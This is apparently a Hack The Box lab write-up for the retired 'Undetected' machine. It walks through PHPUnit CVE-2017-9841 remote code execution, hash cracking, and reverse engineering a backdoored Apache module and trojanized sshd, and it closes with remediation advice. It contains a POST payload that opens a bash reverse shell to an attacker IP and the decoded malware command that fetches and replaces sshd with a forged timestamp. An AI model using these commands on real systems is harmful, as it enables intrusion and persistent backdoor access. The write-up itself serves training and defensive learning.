# HackTheBox — Undetected

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux (Ubuntu)
**Target IP:** 10.10.11.146 *(HTB-assigned, changes per instance)*
**Hostnames:** `djewelry.htb`, `store.djewelry.htb`
**Skills:** PHPUnit unauthenticated RCE (CVE-2017-9841), filesystem triage for ownership artifacts, offline hash cracking, Apache module reverse engineering, backdoored binary analysis (Ghidra)

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Undetected is a medium-rated Linux machine built around a jewelry store site. An outdated, bundled copy of PHPUnit is vulnerable to a well-known unauthenticated remote code execution bug, giving an initial foothold as `www-data`. Hunting through files owned by that account reveals a hex-encoded password hash, which cracks to valid SSH credentials. The real challenge of the box — as its name implies — is a previously-compromised host where an attacker left a backdoored Apache module and a trojanized `sshd` binary; reverse engineering both in a disassembler recovers a hardcoded root password.

## Enumeration

### Nmap

```
22/tcp open  ssh
80/tcp open  http
```

The root site showed nothing of direct interest, but a "Store" link redirected to a new hostname, **`store.djewelry.htb`**, added to `/etc/hosts`. That page presented a login form (non-functional) for what appeared to be a jewelry e-commerce site.

### Directory Enumeration

Fuzzing the store's web root with `ffuf` revealed a large number of `403`/`301` responses, but one directory of interest:

```
/vendor
```

Browsing it revealed a bundled copy of **PHPUnit**, dated **2016** (version 5.6.x) — conspicuously outdated for a site otherwise dated 2021.

## Initial Access

### CVE-2017-9841 — PHPUnit Unauthenticated RCE

PHPUnit versions before 4.8.28 and 5.x before 5.6.3 ship a utility script, `eval-stdin.php`, that evaluates PHP code received via standard input — and when this script is directly web-accessible (as it is when a vendor directory is exposed in the web root), any unauthenticated HTTP request with a PHP payload in its body is executed by the server.

The vulnerable endpoint:

```
http://store.djewelry.htb/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
```

A request was intercepted in Burp Suite, sent to Repeater, converted to a `POST`, and a PHP payload was submitted directly in the request body. After confirming code execution with a simple test payload, a reverse shell payload was submitted in the same way, with a listener running:

```bash
nc -nlvp 9001
```

```http
POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1
Host: store.djewelry.htb
Content-Length: ...

<?php system('bash -c "bash -i >& /dev/tcp/<attacker-ip>/9001 0>&1"'); ?>
```

This returned a shell as **`www-data`**.

### Finding and Cracking a Password Hash

Files owned by `www-data` outside the usual web directories were enumerated:

```bash
find / -user www-data 2>/dev/null | grep -v '/proc\|/run\|/dev\|/var/www'
```

This surfaced an unusual file: `/var/backups/info`. Its contents were hex-encoded; decoding them revealed a SHA-512crypt (`$6$...`) password hash. The hash was cracked offline with Hashcat against the `rockyou` wordlist:

```bash
hashcat pass.hash /usr/share/wordlists/rockyou.txt --force
```

This recovered valid credentials for the user `steven` / `steven1`:

```
steven1 : [REDACTED]
```

### SSH Access

```bash
ssh steven1@10.10.11.146
```

This provided a shell as **`steven1`**, and `user.txt` was retrieved.

## Privilege Escalation

Running **LinPEAS** for further enumeration turned up a mail message from `root` to `steven`, warning about strange, recent behavior in the Apache service — a strong hint that the system had previously been compromised and that evidence of that compromise was the intended path to root (hence the box's name, "Undetected").

### Finding the Backdoored Apache Module

Checking `/usr/lib/apache2/modules` (or `/etc/apache2/mods-available`, depending on the instance) for recently modified files:

```bash
ls --full-time -i | sort -u
```

A file, `mod_reader.so` (sometimes seen as `mod_reader.o`), stood out with a modification date (2021) inconsistent with the rest of the directory. Examining its strings (or disassembling it in Ghidra/radare2) revealed a Base64-encoded command embedded in its `hook_post_config` function:

```bash
echo "<base64-blob>" | base64 -d
```

Decoding it revealed:

```bash
wget sharefiles.xyz/image.jpeg -O /usr/sbin/sshd; touch -d `date +%Y-%m-%d -r /usr/sbin/a2enmod` /usr/sbin/sshd
```

This is the attacker's original persistence mechanism: the real `sshd` binary had been overwritten with a trojanized copy, and its modification timestamp was deliberately matched to another legitimate system binary (`a2enmod`) to avoid detection by timestamp-based forensic checks — the "undetected" backdoor.

### Reverse Engineering the Trojanized `sshd`

The live `/usr/sbin/sshd` binary was pulled from the target to the attacker machine and opened in **Ghidra**. Navigating to the `auth_password` function (the routine responsible for validating SSH password logins) revealed logic that compares the supplied password against a second, hardcoded check in addition to the normal PAM authentication path — the backdoor.

The hardcoded comparison value was obfuscated, stored as a sequence of hex bytes assembled across several lines of decompiled code. These bytes were extracted, reassembled in the correct order, and processed through CyberChef with the following recipe:

1. Swap endianness
2. XOR with key `0x96`
3. From Hex

This recovered the plaintext hardcoded backdoor password for **root**:

```
root : [REDACTED]
```

### Exploitation

```bash
ssh root@10.10.11.146
# password: [REDACTED backdoor password]
```

Because the trojanized `sshd` accepts this hardcoded password for *any* account check in `auth_password` (including `root`), this logged in directly as root. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2017-9841 (PHPUnit RCE) | An outdated PHPUnit testing utility (`eval-stdin.php`) was bundled inside a web-accessible `vendor/` directory | Never deploy development/testing dependencies (like PHPUnit) to a production web root; exclude `vendor/`'s test utilities from deployment, or block access to them at the web server level |
| Hex-encoded credential left in a backup file | A password hash was stored in a world-readable location (`/var/backups`) | Restrict permissions on any file containing credentials, hashed or not; avoid leaving credential material in generic backup locations |
| Weak/crackable password | Password was present in common wordlists | Enforce strong, unique passwords resistant to dictionary attacks |
| Trojanized `sshd` binary with a hardcoded backdoor password | A prior compromise replaced the system's SSH daemon with a backdoored binary, with its timestamp forged to evade basic forensic review | Use binary integrity verification (checksums against known-good packages, or a package manager's verification tools) regularly; monitor critical system binaries with file integrity monitoring (e.g. AIDE, Tripwire) rather than relying on timestamps alone; rebuild from a known-clean image after any suspected compromise rather than trusting the existing binaries |

## Tools Used

- `nmap` — port/service scanning
- `ffuf` — directory enumeration
- Burp Suite — PHPUnit RCE payload delivery
- `netcat` — reverse shell listener
- `find` / `grep` — filesystem triage for ownership artifacts
- Hashcat — offline password hash cracking
- `ssh` — remote access
- LinPEAS — privilege escalation enumeration
- Ghidra / radare2 — reverse engineering the backdoored Apache module and `sshd` binary
- CyberChef — decoding the obfuscated backdoor password (endian swap + XOR + hex decode)
